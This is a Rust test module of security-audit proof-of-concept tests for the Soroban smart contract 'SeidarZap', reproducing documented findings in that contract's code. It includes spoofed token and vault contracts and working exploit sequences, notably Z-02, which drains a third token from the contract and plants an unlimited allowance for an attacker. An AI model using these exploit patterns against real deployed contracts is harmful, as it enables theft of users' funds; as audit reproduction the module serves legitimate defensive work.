#![cfg(test)]

//! Security audit proof-of-concept tests for `SeidarZap` (2026-12-13).
//!
//! Each test in this module reproduces a concrete finding documented in
//! `contracts/zap/AUDIT.md` against the current contract code. All tests pass
//! on the current (unpatched) contract because they assert the exact defective
//! or exploitable behavior observed during the audit.

extern crate std;

use crate::{
    PoolCall, PoolPull, Pull, SeidarZap, SeidarZapClient, SwapCall, VaultKind, ZenexExit, ZenexOpen,
};
use soroban_sdk::{
    contract, contractimpl, contracttype,
    testutils::{Address as _, Ledger, MockAuth, MockAuthInvoke},
    token::{Client as TokenClient, StellarAssetClient},
    vec, Address, Env, IntoVal, Symbol, Val, Vec,
};

// ---------------------------------------------------------------------------
// Minimal harnesses mirroring real AMM behavior & adversarial contracts
// ---------------------------------------------------------------------------

#[contract]
pub struct PartialPullPool;

#[contractimpl]
impl PartialPullPool {
    /// Mirrors real AMMs (Soroswap add_liquidity, Aquarius deposit, Phoenix provide_liquidity,
    /// Sushi mint) that pull optimal ratio amounts `<= desired` or refund unused tokens to `caller`.
    pub fn deposit_with_refund(
        e: Env,
        caller: Address,
        token_a: Address,
        pull_a: i128,
        refund_a: i128,
        token_b: Address,
        pull_b: i128,
        refund_b: i128,
    ) {
        let me = e.current_contract_address();
        if pull_a > 0 {
            TokenClient::new(&e, &token_a).transfer(&caller, &me, &pull_a);
        }
        if refund_a > 0 {
            TokenClient::new(&e, &token_a).transfer(&me, &caller, &refund_a);
        }
        if pull_b > 0 {
            TokenClient::new(&e, &token_b).transfer(&caller, &me, &pull_b);
        }
        if refund_b > 0 {
            TokenClient::new(&e, &token_b).transfer(&me, &caller, &refund_b);
        }
    }

    /// Mirrors real 2-asset AMM withdrawals (Soroswap remove_liquidity, Aquarius withdraw,
    /// Phoenix withdraw_liquidity, Comet exit_pool, Curve remove_liquidity, Sushi collect)
    /// that return BOTH pool legs to `to`.
    pub fn withdraw_pair(
        e: Env,
        to: Address,
        token_a: Address,
        amt_a: i128,
        token_b: Address,
        amt_b: i128,
    ) {
        let me = e.current_contract_address();
        TokenClient::new(&e, &token_a).transfer(&me, &to, &amt_a);
        TokenClient::new(&e, &token_b).transfer(&me, &to, &amt_b);
    }

    /// No-op deposit (mints 0 LP shares).
    pub fn noop_deposit(_e: Env) {}
}

#[contract]
pub struct SimpleDex;

#[contractimpl]
impl SimpleDex {
    pub fn swap(
        e: Env,
        caller: Address,
        token_in: Address,
        pull_amt: i128,
        token_out: Address,
        pay_amt: i128,
    ) {
        let me = e.current_contract_address();
        if pull_amt > 0 {
            TokenClient::new(&e, &token_in).transfer(&caller, &me, &pull_amt);
        }
        if pay_amt > 0 {
            TokenClient::new(&e, &token_out).transfer(&me, &caller, &pay_amt);
        }
    }
}

/// Attacker-deployed fake token whose `balance()` returns 0 on odd calls and `1` on even calls
/// to satisfy `run_swap`'s balance-delta check even when `swap.contract` is an arbitrary third SAC!
#[contract]
pub struct SpoofToken;

#[contracttype]
enum SpoofKey {
    Calls,
}

#[contractimpl]
impl SpoofToken {
    pub fn balance(e: Env, _id: Address) -> i128 {
        let n: u32 = e.storage().instance().get(&SpoofKey::Calls).unwrap_or(0);
        e.storage().instance().set(&SpoofKey::Calls, &(n + 1));
        // Call 0 (out_before): 0 -> Call 1 (out_after): 100 -> received = 100!
        if n == 0 { 0 } else { 100 }
    }

    pub fn transfer(_e: Env, _from: Address, _to: Address, _amount: i128) {}
}

/// Attacker-deployed fake vault that always reports increasing user share balance.
#[contract]
pub struct SpoofVault;

#[contracttype]
enum SvKey {
    Calls,
}

#[contractimpl]
impl SpoofVault {
    pub fn balance(e: Env, _id: Address) -> i128 {
        let n: u32 = e.storage().instance().get(&SvKey::Calls).unwrap_or(0);
        e.storage().instance().set(&SvKey::Calls, &(n + 1));
        if n == 0 { 0 } else { 100 }
    }

    pub fn deposit(_e: Env, _assets: i128, _receiver: Address, _from: Address, _operator: Address) -> i128 {
        100
    }
}

/// Minimal Zenex mock for Z-07 validation tests.
#[contract]
pub struct AuditZenexMarket;

#[contracttype]
enum AzKey {
    Collateral,
    ExecFee,
    Count,
}

#[contractimpl]
impl AuditZenexMarket {
    pub fn init(e: Env, collateral: Address, exec_fee: i128) {
        e.storage().instance().set(&AzKey::Collateral, &collateral);
        e.storage().instance().set(&AzKey::ExecFee, &exec_fee);
        e.storage().instance().set(&AzKey::Count, &0u32);
    }

    #[allow(clippy::too_many_arguments)]
    pub fn create_order(
        e: Env,
        user: Address,
        _is_long: bool,
        _kind: u32,
        _notional: i128,
        margin: i128,
        _trigger_price: i128,
        _price_bound: i128,
        _expiration_ledger: u32,
    ) -> u32 {
        user.require_auth();
        let collateral: Address = e.storage().instance().get(&AzKey::Collateral).unwrap();
        let exec_fee: i128 = e.storage().instance().get(&AzKey::ExecFee).unwrap();
        let pull = margin + exec_fee;
        if pull > 0 {
            TokenClient::new(&e, &collateral).transfer(&user, &e.current_contract_address(), &pull);
        }
        let c: u32 = e.storage().instance().get(&AzKey::Count).unwrap_or(0) + 1;
        e.storage().instance().set(&AzKey::Count, &c);
        c
    }

    pub fn count(e: Env) -> u32 {
        e.storage().instance().get(&AzKey::Count).unwrap_or(0)
    }
}

fn new_env() -> Env {
    let e = Env::default();
    e.ledger().with_mut(|l| {
        l.timestamp = 1_700_000_000;
        l.sequence_number = 100_000;
    });
    e
}

// ---------------------------------------------------------------------------
// Z-01 (CRITICAL): zap_pool_deposit permanently traps unpulled/refunded tokens
// ---------------------------------------------------------------------------

#[test]
fn poc_z01_pool_deposit_traps_unpulled_and_refunded_tokens() {
    let e = new_env();
    e.mock_all_auths();

    let admin = Address::generate(&e);
    let user = Address::generate(&e);
    let xlm = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let usdc = e.register_stellar_asset_contract_v2(admin).address();
    let zap = e.register(SeidarZap, ());
    let dex = e.register(SimpleDex, ());
    let pool = e.register(PartialPullPool, ());

    StellarAssetClient::new(&e, &xlm).mint(&user, &1_000_000_000);
    StellarAssetClient::new(&e, &usdc).mint(&dex, &10_000_000_000);

    // User brings 100 XLM; swaps 50 XLM -> 100 USDC (50 XLM remains unspent for the other pool leg).
    let swap = SwapCall {
        contract: dex.clone(),
        function: Symbol::new(&e, "swap"),
        args: (zap.clone(), xlm.clone(), 500_000_000i128, usdc.clone(), 1_000_000_000i128).into_val(&e),
        pulls: vec![&e, Pull { to: dex.clone(), amount: 500_000_000 }],
    };

    // Pre-authorize up to 50 XLM + 100 USDC, but due to pool price ratio the pool only uses
    // 40 XLM (refunds 10 XLM) and 70 USDC (refunds 30 USDC) back to `caller = zap`.
    let call = PoolCall {
        contract: pool.clone(),
        function: Symbol::new(&e, "deposit_with_refund"),
        args: (
            zap.clone(),
            xlm.clone(),
            500_000_000i128,
            100_000_000i128, // 10 XLM refunded to zap
            usdc.clone(),
            1_000_000_000i128,
            300_000_000i128, // 30 USDC refunded to zap
        )
            .into_val(&e),
        pulls: vec![
            &e,
            PoolPull { token: xlm.clone(), to: pool.clone(), amount: 500_000_000 },
            PoolPull { token: usdc.clone(), to: pool.clone(), amount: 1_000_000_000 },
        ],
    };

    SeidarZapClient::new(&e, &zap).zap_pool_deposit(
        &user, &xlm, &1_000_000_000, &usdc, &swap, &1_000_000_000, &call, &None, &0, &1_700_001_000,
    );

    // BUG PROVEN: Because zap_pool_deposit computes `refund = received - pulled_out` using the
    // pre-authorized amounts instead of actual balance deltas, the user got 0 refund and
    // 10 XLM + 30 USDC are permanently stranded inside SeidarZap!
    assert_eq!(TokenClient::new(&e, &xlm).balance(&user), 0);
    assert_eq!(TokenClient::new(&e, &usdc).balance(&user), 0);
    assert_eq!(TokenClient::new(&e, &xlm).balance(&zap), 100_000_000);
    assert_eq!(TokenClient::new(&e, &usdc).balance(&zap), 300_000_000);
}

// ---------------------------------------------------------------------------
// Z-02 (CRITICAL): Direct-invoker bypass drains ANY third token or plants
//                  infinite `approve` allowance on SeidarZap (STRICT REAL AUTH!)
// ---------------------------------------------------------------------------

#[test]
fn poc_z02_real_auth_pool_deposit_drains_any_third_token_via_direct_invoker() {
    let e = new_env();
    e.mock_all_auths();

    let admin = Address::generate(&e);
    let attacker = Address::generate(&e);
    let xlm = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let aqua = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let usdc = e.register_stellar_asset_contract_v2(admin).address();
    let zap = e.register(SeidarZap, ());
    let dex = e.register(SimpleDex, ());

    // 10,000 USDC sits in SeidarZap (stray deposit, or trapped by Z-01 / Z-03).
    let victim_usdc: i128 = 100_000_000_000;
    StellarAssetClient::new(&e, &usdc).mint(&zap, &victim_usdc);
    // Attacker only needs 1 stroop of XLM (and DEX has 1 stroop of AQUA).
    StellarAssetClient::new(&e, &xlm).mint(&attacker, &1);
    StellarAssetClient::new(&e, &aqua).mint(&dex, &1);

    let swap = SwapCall {
        contract: dex.clone(),
        function: Symbol::new(&e, "swap"),
        args: (zap.clone(), xlm.clone(), 1i128, aqua.clone(), 1i128).into_val(&e),
        pulls: vec![&e, Pull { to: dex.clone(), amount: 1 }],
    };

    // EXPLOIT: Set `pool.contract = USDC` (distinct from XLM & AQUA!), `function = "transfer"`.
    // Because SeidarZap invokes USDC directly, Soroban host AUTOMATICALLY authorizes
    // `from = SeidarZap` without any `authorize_as_current_contract` entry!
    let evil_pool = PoolCall {
        contract: usdc.clone(),
        function: Symbol::new(&e, "transfer"),
        args: (zap.clone(), attacker.clone(), victim_usdc).into_val(&e),
        pulls: vec![&e, PoolPull { token: aqua.clone(), to: attacker.clone(), amount: 1 }],
    };

    // STRICT REAL AUTH: grant ONLY attacker's own root + 1-stroop XLM transfer.
    // SeidarZap's invocation of USDC.transfer runs under REAL Soroban host auth!
    let sub_in = MockAuthInvoke {
        contract: &xlm,
        fn_name: "transfer",
        args: (attacker.clone(), zap.clone(), 1i128).into_val(&e),
        sub_invokes: &[],
    };
    let root = MockAuthInvoke {
        contract: &zap,
        fn_name: "zap_pool_deposit",
        args: (
            attacker.clone(),
            xlm.clone(),
            1i128,
            aqua.clone(),
            swap.clone(),
            1i128,
            evil_pool.clone(),
            Option::<Address>::None,
            0i128,
            1_700_001_000u64,
        )
            .into_val(&e),
        sub_invokes: &[sub_in],
    };

    SeidarZapClient::new(&e, &zap)
        .mock_auths(&[MockAuth { address: &attacker, invoke: &root }])
        .zap_pool_deposit(
            &attacker,
            &xlm,
            &1,
            &aqua,
            &swap,
            &1,
            &evil_pool,
            &None,
            &0,
            &1_700_001_000,
        );

    // EXPLOIT SUCCEEDED UNDER REAL AUTH: Attacker drained 100% of USDC from SeidarZap!
    assert_eq!(TokenClient::new(&e, &usdc).balance(&attacker), victim_usdc);
    assert_eq!(TokenClient::new(&e, &usdc).balance(&zap), 0);
}

#[test]
fn poc_z02_real_auth_pool_deposit_plants_infinite_allowance_on_zap() {
    let e = new_env();
    e.mock_all_auths();

    let admin = Address::generate(&e);
    let attacker = Address::generate(&e);
    let xlm = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let aqua = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let usdc = e.register_stellar_asset_contract_v2(admin).address();
    let zap = e.register(SeidarZap, ());
    let dex = e.register(SimpleDex, ());

    // SeidarZap holds 0 USDC today (Day-1 attack right after deployment!).
    assert_eq!(TokenClient::new(&e, &usdc).balance(&zap), 0);
    StellarAssetClient::new(&e, &xlm).mint(&attacker, &1);
    StellarAssetClient::new(&e, &aqua).mint(&dex, &1);

    let swap = SwapCall {
        contract: dex.clone(),
        function: Symbol::new(&e, "swap"),
        args: (zap.clone(), xlm.clone(), 1i128, aqua.clone(), 1i128).into_val(&e),
        pulls: vec![&e, Pull { to: dex.clone(), amount: 1 }],
    };

    // Plant permanent i128::MAX allowance on SeidarZap's USDC to attacker!
    let live_until: u32 = 200_000;
    let plant_approve = PoolCall {
        contract: usdc.clone(),
        function: Symbol::new(&e, "approve"),
        args: (zap.clone(), attacker.clone(), i128::MAX, live_until).into_val(&e),
        pulls: vec![&e, PoolPull { token: aqua.clone(), to: attacker.clone(), amount: 1 }],
    };

    let sub_in = MockAuthInvoke {
        contract: &xlm,
        fn_name: "transfer",
        args: (attacker.clone(), zap.clone(), 1i128).into_val(&e),
        sub_invokes: &[],
    };
    let root = MockAuthInvoke {
        contract: &zap,
        fn_name: "zap_pool_deposit",
        args: (
            attacker.clone(),
            xlm.clone(),
            1i128,
            aqua.clone(),
            swap.clone(),
            1i128,
            plant_approve.clone(),
            Option::<Address>::None,
            0i128,
            1_700_001_000u64,
        )
            .into_val(&e),
        sub_invokes: &[sub_in],
    };

    SeidarZapClient::new(&e, &zap)
        .mock_auths(&[MockAuth { address: &attacker, invoke: &root }])
        .zap_pool_deposit(
            &attacker,
            &xlm,
            &1,
            &aqua,
            &swap,
            &1,
            &plant_approve,
            &None,
            &0,
            &1_700_001_000,
        );

    // Verify attacker now holds i128::MAX allowance over SeidarZap's USDC!
    let usdc_client = TokenClient::new(&e, &usdc);
    assert_eq!(usdc_client.allowance(&zap, &attacker), i128::MAX);

    // Later, 5,000 USDC arrives at SeidarZap; attacker sweeps it with transfer_from!
    e.mock_all_auths();
    StellarAssetClient::new(&e, &usdc).mint(&zap, &50_000_000_000);
    let tf_auth = MockAuthInvoke {
        contract: &usdc,
        fn_name: "transfer_from",
        args: (attacker.clone(), zap.clone(), attacker.clone(), 50_000_000_000i128).into_val(&e),
        sub_invokes: &[],
    };
    usdc_client
        .mock_auths(&[MockAuth { address: &attacker, invoke: &tf_auth }])
        .transfer_from(&attacker, &zap, &attacker, &50_000_000_000);
    assert_eq!(usdc_client.balance(&attacker), 50_000_000_000);
    assert_eq!(usdc_client.balance(&zap), 0);
}

#[test]
fn poc_z02_real_auth_swap_call_in_vault_zap_also_drains_third_token() {
    let e = new_env();
    e.mock_all_auths();

    let admin = Address::generate(&e);
    let attacker = Address::generate(&e);
    let xlm = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let usdc = e.register_stellar_asset_contract_v2(admin).address();
    let spoof_tok = e.register(SpoofToken, ());
    let spoof_vault = e.register(SpoofVault, ());
    let zap = e.register(SeidarZap, ());

    let victim_usdc: i128 = 25_000_000_000;
    StellarAssetClient::new(&e, &usdc).mint(&zap, &victim_usdc);
    StellarAssetClient::new(&e, &xlm).mint(&attacker, &1);

    // Even in zap_vault_deposit (not just pool zaps), swap.contract = USDC works when paired
    // with a spoofed vault_asset + vault!
    let evil_swap = SwapCall {
        contract: usdc.clone(),
        function: Symbol::new(&e, "transfer"),
        args: (zap.clone(), attacker.clone(), victim_usdc).into_val(&e),
        pulls: vec![&e, Pull { to: attacker.clone(), amount: 1 }],
    };

    let sub_in = MockAuthInvoke {
        contract: &xlm,
        fn_name: "transfer",
        args: (attacker.clone(), zap.clone(), 1i128).into_val(&e),
        sub_invokes: &[],
    };
    let root = MockAuthInvoke {
        contract: &zap,
        fn_name: "zap_vault_deposit",
        args: (
            attacker.clone(),
            spoof_vault.clone(),
            VaultKind::Erc4626,
            xlm.clone(),
            1i128,
            spoof_tok.clone(),
            evil_swap.clone(),
            100i128,
            100i128,
            true,
            1_700_001_000u64,
        )
            .into_val(&e),
        sub_invokes: &[sub_in],
    };

    SeidarZapClient::new(&e, &zap)
        .mock_auths(&[MockAuth { address: &attacker, invoke: &root }])
        .zap_vault_deposit(
            &attacker,
            &spoof_vault,
            &VaultKind::Erc4626,
            &xlm,
            &1,
            &spoof_tok,
            &evil_swap,
            &100,
            &100,
            &true,
            &1_700_001_000,
        );

    assert_eq!(TokenClient::new(&e, &usdc).balance(&attacker), victim_usdc);
    assert_eq!(TokenClient::new(&e, &usdc).balance(&zap), 0);
}

// ---------------------------------------------------------------------------
// Z-03 (HIGH): zap_pool_withdraw traps the second withdrawn pool token
// ---------------------------------------------------------------------------

#[test]
fn poc_z03_pool_withdraw_traps_second_pool_token_in_zap() {
    let e = new_env();
    e.mock_all_auths();

    let admin = Address::generate(&e);
    let user = Address::generate(&e);
    let xlm = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let usdc = e.register_stellar_asset_contract_v2(admin).address();
    let zap = e.register(SeidarZap, ());
    let dex = e.register(SimpleDex, ());
    let pool = e.register(PartialPullPool, ());

    // Pool holds 10 XLM + 100 USDC belonging to user's LP position; DEX holds USDC for swapping XLM.
    StellarAssetClient::new(&e, &xlm).mint(&pool, &100_000_000);
    StellarAssetClient::new(&e, &usdc).mint(&pool, &1_000_000_000);
    StellarAssetClient::new(&e, &usdc).mint(&dex, &10_000_000_000);

    // User withdraws from XLM/USDC pool wanting all USDC:
    // Pool sends BOTH 10 XLM AND 100 USDC to `zap`, then zap swaps 10 XLM -> 20 USDC.
    let call = PoolCall {
        contract: pool.clone(),
        function: Symbol::new(&e, "withdraw_pair"),
        args: (zap.clone(), xlm.clone(), 100_000_000i128, usdc.clone(), 1_000_000_000i128).into_val(&e),
        pulls: vec![&e],
    };
    let swap = SwapCall {
        contract: dex.clone(),
        function: Symbol::new(&e, "swap"),
        args: (zap.clone(), xlm.clone(), 100_000_000i128, usdc.clone(), 200_000_000i128).into_val(&e),
        pulls: vec![&e, Pull { to: dex.clone(), amount: 100_000_000 }],
    };

    let received = SeidarZapClient::new(&e, &zap).zap_pool_withdraw(
        &user, &call, &xlm, &100_000_000, &usdc, &swap, &200_000_000, &1_700_001_000,
    );

    // BUG PROVEN: User expected 120 USDC (100 from pool + 20 from swap), but only received 20 USDC!
    // The 100 USDC withdrawn directly from the pool is permanently stranded inside SeidarZap!
    assert_eq!(received, 200_000_000);
    assert_eq!(TokenClient::new(&e, &usdc).balance(&user), 200_000_000);
    assert_eq!(TokenClient::new(&e, &usdc).balance(&zap), 1_000_000_000);
}

// ---------------------------------------------------------------------------
// Z-06 (MEDIUM): zap_pool_deposit min_shares & share_token validation flaws
// ---------------------------------------------------------------------------

#[test]
fn poc_z06_pool_deposit_allows_zero_min_shares_and_ignores_min_shares_when_none() {
    let e = new_env();
    e.mock_all_auths();

    let admin = Address::generate(&e);
    let user = Address::generate(&e);
    let xlm = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let usdc = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let lp = e.register_stellar_asset_contract_v2(admin).address();
    let zap = e.register(SeidarZap, ());
    let dex = e.register(SimpleDex, ());
    let pool = e.register(PartialPullPool, ());

    StellarAssetClient::new(&e, &xlm).mint(&user, &2_000);
    StellarAssetClient::new(&e, &usdc).mint(&dex, &2_000);

    let swap = SwapCall {
        contract: dex.clone(),
        function: Symbol::new(&e, "swap"),
        args: (zap.clone(), xlm.clone(), 1_000i128, usdc.clone(), 1_000i128).into_val(&e),
        pulls: vec![&e, Pull { to: dex.clone(), amount: 1_000 }],
    };
    let noop_pool = PoolCall {
        contract: pool.clone(),
        function: Symbol::new(&e, "noop_deposit"),
        args: Vec::<Val>::new(&e),
        pulls: vec![&e, PoolPull { token: usdc.clone(), to: pool.clone(), amount: 1_000 }],
    };

    // 1. share_token = Some(lp) with min_shares = 0 succeeds even though 0 LP shares were minted!
    let got1 = SeidarZapClient::new(&e, &zap).zap_pool_deposit(
        &user, &xlm, &1_000, &usdc, &swap, &1_000, &noop_pool, &Some(lp), &0, &1_700_001_000,
    );
    assert_eq!(got1, 0);

    // 2. share_token = None with min_shares = 999_999 silently ignores min_shares and succeeds!
    let got2 = SeidarZapClient::new(&e, &zap).zap_pool_deposit(
        &user, &xlm, &1_000, &usdc, &swap, &1_000, &noop_pool, &None, &999_999, &1_700_001_000,
    );
    assert_eq!(got2, 0);
}

// ---------------------------------------------------------------------------
// Z-07 (MEDIUM): zap_zenex_open accepts unbounded Market price_bound,
//                negative trigger_price, duplicate exit kinds, and drains
//                pre-existing user USDC when exec_fee_total is understated
// ---------------------------------------------------------------------------

#[test]
fn poc_z07_zenex_open_validation_gaps_and_preexisting_balance_drain() {
    let e = new_env();
    e.mock_all_auths();

    let admin = Address::generate(&e);
    let user = Address::generate(&e);
    let xlm = e.register_stellar_asset_contract_v2(admin.clone()).address();
    let usdc = e.register_stellar_asset_contract_v2(admin).address();
    let zap = e.register(SeidarZap, ());
    let dex = e.register(SimpleDex, ());
    let market = e.register(AuditZenexMarket, ());

    let real_exec_fee: i128 = 50_000_000; // 5 USDC per order
    AuditZenexMarketClient::new(&e, &market).init(&usdc, &real_exec_fee);

    // User already holds 20 USDC in wallet before calling zap_zenex_open!
    StellarAssetClient::new(&e, &usdc).mint(&user, &200_000_000);
    StellarAssetClient::new(&e, &xlm).mint(&user, &5_000_000_000);
    StellarAssetClient::new(&e, &usdc).mint(&dex, &10_000_000_000);

    // Swap produces exactly 100 USDC (= margin), caller passes exec_fee_total = 0.
    let swap = SwapCall {
        contract: dex.clone(),
        function: Symbol::new(&e, "swap"),
        args: (zap.clone(), xlm.clone(), 5_000_000_000i128, usdc.clone(), 1_000_000_000i128).into_val(&e),
        pulls: vec![&e, Pull { to: dex.clone(), amount: 5_000_000_000 }],
    };

    // Unbounded price_bound == 0 on Market order, negative trigger_price == -1,
    // duplicate TP exits [kind 4, kind 4], and exec_fee_total == 0!
    let bad_order = ZenexOpen {
        market: market.clone(),
        is_long: true,
        kind: 0, // MarketIncrease
        notional: 5_000_000_000,
        margin: 1_000_000_000,
        trigger_price: -1, // negative trigger allowed on kind == 0!
        price_bound: 0,    // unbounded execution price allowed on Market order!
        expiration_ledger: 100_120,
        exec_fee_total: 0, // understated!
        exits: vec![
            &e,
            ZenexExit { kind: 4, notional: i128::MAX, trigger_price: 300_000_000_000_000_000, expiration_ledger: 200_000 },
            ZenexExit { kind: 4, notional: i128::MAX, trigger_price: 350_000_000_000_000_000, expiration_ledger: 200_000 },
        ],
    };

    SeidarZapClient::new(&e, &zap).zap_zenex_open(
        &user, &xlm, &5_000_000_000, &usdc, &swap, &1_000_000_000, &bad_order, &1_700_001_000,
    );

    // All 3 orders (main + 2 duplicate TPs) were accepted AND 15 USDC was silently pulled
    // from the user's pre-existing wallet balance (20 USDC -> 5 USDC)!
    assert_eq!(AuditZenexMarketClient::new(&e, &market).count(), 3);
    assert_eq!(TokenClient::new(&e, &usdc).balance(&user), 50_000_000);
}
